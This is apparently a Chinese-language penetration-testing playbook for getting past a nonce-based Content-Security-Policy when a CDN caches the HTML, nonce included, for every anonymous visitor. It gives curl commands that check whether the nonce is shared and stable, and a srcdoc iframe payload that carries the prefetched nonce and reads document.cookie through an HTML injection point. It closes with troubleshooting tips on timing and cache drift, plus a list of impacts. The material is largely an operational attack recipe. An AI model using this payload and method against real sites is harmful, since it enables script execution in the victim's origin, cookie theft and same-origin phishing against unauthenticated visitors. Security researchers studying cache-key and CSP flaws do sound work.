# CDN 缓存共享 CSP nonce → srcdoc iframe 在源内执行脚本

## 原理（一句话）
CDN 缓存了整份 HTML（含 `Content-Security-Policy` 响应头里的 `nonce-...`），而缓存键只按 `sessionid` 一类 cookie 分流。所有**未登录**访客拿到同一份缓存文档 → 同一个 nonce → 攻击者可预取 nonce 并写进注入的脚本里。

配合 `<iframe srcdoc="...">`：
- `srcdoc` 文档**继承父页 CSP**（不是独立策略）
- `srcdoc` 文档**继承父页 origin**
- innerHTML 惰性不执行 `<script>`，但会真实创建 `<iframe>`；iframe 内的脚本按 srcdoc 文档执行

所以「HTML 注入 + 严格 CSP」这个组合被绕过：不需 `unsafe-inline`，不需外部脚本域。

## 前置
- 目标有 CDN（本例 CloudFront），HTML 可缓存（`x-cache: Hit`）
- 缓存键只按 sessionid（或类似「登录态标识」）分流，CSP nonce 不在键里
- 存在任意 innerHTML / dangerouslySetInnerHTML 注入点（可用第三方可写数据源、URL 参数等落地）
- 受害者为**未登录访客**（无 sessionid）：其文档来自同一份共享缓存、nonce 可预知

## 步骤

### 1) 判 nonce 是否进缓存键（3 组请求）
```bash
U='https://<HOST>/markets/'
# A. 无 Cookie（预取，记下 nonce 与 x-cache）
curl -sS --noproxy '*' -D - -o /dev/null "$U" | grep -Ei 'content-security-policy|x-cache'
# B. 仅非 sessionid Cookie（a=1 / g_state=xyz / csrftoken=C1 / uid=1）
curl -sS --noproxy '*' -D - -o /dev/null "$U" \
  -H 'Cookie: a=1; g_state=xyz; csrftoken=C1; uid=1' | grep -Ei 'content-security-policy|x-cache'
# C. 带 sessionid（应分到独立缓存文档）
curl -sS --noproxy '*' -D - -o /dev/null "$U" -H 'Cookie: sessionid=S1' \
  | grep -Ei 'content-security-policy|x-cache'
```
判据：
- A 与 B 的 `nonce-` 相同且 `x-cache: Hit` ⇒ 非 sessionid 的 cookie 不影响缓存键
- C 的 nonce 不同、首次 `Miss`（同值二次 `Hit` 且 nonce 稳定）⇒ 缓存键只按 sessionid
- 用两个全新浏览器上下文重复 A，nonce 必须一致（`nonce_same=true`）

### 2) 端到端（真实页面 + 注入）
```python
payload = ('<iframe srcdoc="<script nonce=%s>'
           'parent.__e2e=1;parent.__ck=document.cookie</script>"></iframe>MARKER' % nonce)
# 通过既有 HTML 注入 sink 让 payload 落地（innerHTML 语义）
```
断言：
- `window.__e2e === 1` → 脚本在目标源执行
- `document.cookie` 可读（非 HttpOnly 的会话/追踪 cookie）

### 3) 必做对照（否则结论不可信）
- srcdoc 内**去掉 nonce** 的内联脚本 → 必须被拦（window 标志不置位）
- `<img onerror>` → 被拦
- `<script src="https://<白名单域>/...">` → 应可执行（证明 CSP 是「白名单+nonce」而非完全失效）

## 失败时的常见原因
- 用 curl 只打一次就断言「nonce 固定」：先确认 `x-cache: Hit`，且排除 POP 漂移（换出口/连打多次）
- 受害者带 sessionid：其文档单独缓存、nonce 未知 → 本条不适用，别硬写「会话劫持」
- 注入点用 `textContent`/转义渲染：iframe 不落地
- srcdoc 里 nonce 写错（含 `=`、`/`、`+` 字符被 HTML 属性转义破坏）→ 用双引号属性、原样拼接
- 缓存 TTL 很短（本例 ≤120s）：预取后尽快投递，或循环刷新 nonce
- CSP 里 `frame-src`/`child-src` 若限制 `srcdoc`（少见于默认策略），需另找注入载体

## 影响
未登录访客可在目标主源执行任意 JS：读非 HttpOnly cookie、改 DOM 做同源钓鱼、以受害者身份发同源请求。定级取决于注入点的持久性（存储型可长期投递）。